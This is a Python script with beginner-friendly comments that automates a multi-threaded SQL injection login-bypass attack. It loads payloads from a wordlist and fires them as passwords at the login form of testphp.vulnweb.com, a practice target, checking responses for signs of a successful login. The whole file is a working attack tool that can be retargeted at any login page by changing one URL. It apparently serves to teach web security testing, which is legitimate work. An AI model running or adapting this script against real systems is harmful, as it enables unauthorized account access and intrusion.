import requests # Our "virtual browser" to send HTTP requests to the website
import concurrent.futures # Our "cloning machine" to hire multiple workers (threads)

# --- THE SETUP ---
target_url = "http://testphp.vulnweb.com/userinfo.php" # The exact URL processing the login
target_username = "test" # The account we are trying to bypass
wordlist_file = "sqli.txt" # The text file containing our SQL injection math tricks

# --- 1. THE GIANT STOP SIGN (Global Flag) ---
# We use this to tell all our workers to stop attacking if someone finds the answer.
# It starts as False (meaning "keep going!").
password_found = False

# --- 2. THE WORKER INSTRUCTIONS ---
# This function contains the exact steps every single worker will follow.
def attempt_login(password):
    
    # Tell the worker to look at the global stop sign at the top of the script, 
    # not create a new local one.
    global password_found
    
    # The worker checks: "Did another worker already find the answer?"
    # If the sign says True, the worker drops their tools and goes home (return).
    if password_found:
        return

    # Print what payload this specific worker is trying
    print(f"[*] Trying: {password}")
    
    # Bundle up the payload to match the website's HTML form inputs
    login_data = {
        "uname": target_username, # The username
        "pass": password          # The SQL Injection trick (e.g., ' OR 1=1 --)
    }
    
    try:
        # Fire the POST request at the server and wait up to 3 seconds for a reply
        response = requests.post(target_url, data=login_data, timeout=3)
        
        # SMART LOGIC: Read the raw HTML that comes back. 
        # If the website accidentally prints "logout" or "welcome", we know we got inside!
        if "logout" in response.text.lower() or "welcome" in response.text.lower():
            print(f"\n[+] BINGO! SUCCESS! The payload is: {password}")
            
            # CHANGE THE STOP SIGN TO TRUE!
            # This instantly tells all other active workers to stop attacking.
            password_found = True 
            
    except requests.exceptions.RequestException:
        # If the server crashes or the internet drops, just ignore it and keep going
        pass 

# --- 3. LOAD THE AMMUNITION ---
print(f"[*] Loading ammunition from {wordlist_file}...")

# Open the text file in "read" ("r") mode
with open(wordlist_file, "r") as file:
    # Loop through every line in the file, use .strip() to delete the invisible 
    # "Enter" keys, and save the clean payloads into a Python List.
    passwords_to_test = [line.strip() for line in file]

print(f"[*] Loaded {len(passwords_to_test)} payloads. Commencing MULTI-THREADED attack...\n")

# --- 4. EXECUTE THE MULTI-THREADING MAGIC ---
# The ThreadPoolExecutor acts as the "Boss". 
# max_workers=10 means the Boss hires 10 workers at the exact same time.
with concurrent.futures.ThreadPoolExecutor(max_workers=10) as executor:
    
    # executor.map tells the Boss to take our list of payloads (passwords_to_test)
    # and hand them out to the workers, telling them to follow the 'attempt_login' instructions.
    executor.map(attempt_login, passwords_to_test)

# --- 5. FINAL CHECK ---
# After all workers finish the list, check the Stop Sign one last time.
# If it's still False, none of our tricks worked.
if not password_found:
    print("\n[-] Scan complete. The target is not vulnerable to these payloads.")